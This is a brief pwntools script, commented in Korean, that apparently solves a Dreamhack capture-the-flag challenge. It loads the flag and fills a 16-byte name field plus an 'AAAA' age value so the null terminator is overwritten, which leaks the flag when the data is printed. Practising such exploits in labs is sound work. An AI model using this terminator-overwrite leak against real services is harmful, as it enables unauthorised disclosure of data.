from pwn import *

p = remote('host3.dreamhack.games', 16423)

# 플래그 로드
p.sendlineafter(b"> ", b"3")

# 이름 16바이트 + 나이(AAAA) 입력으로 NULL 제거
p.sendlineafter(b"> ", b"1")
p.sendafter(b"Name: ", b"A" * 16)
p.sendlineafter(b"Age: ", b"1094795585")

# 출력 후 바로 확인
p.sendlineafter(b"> ", b"2")
p.interactive()
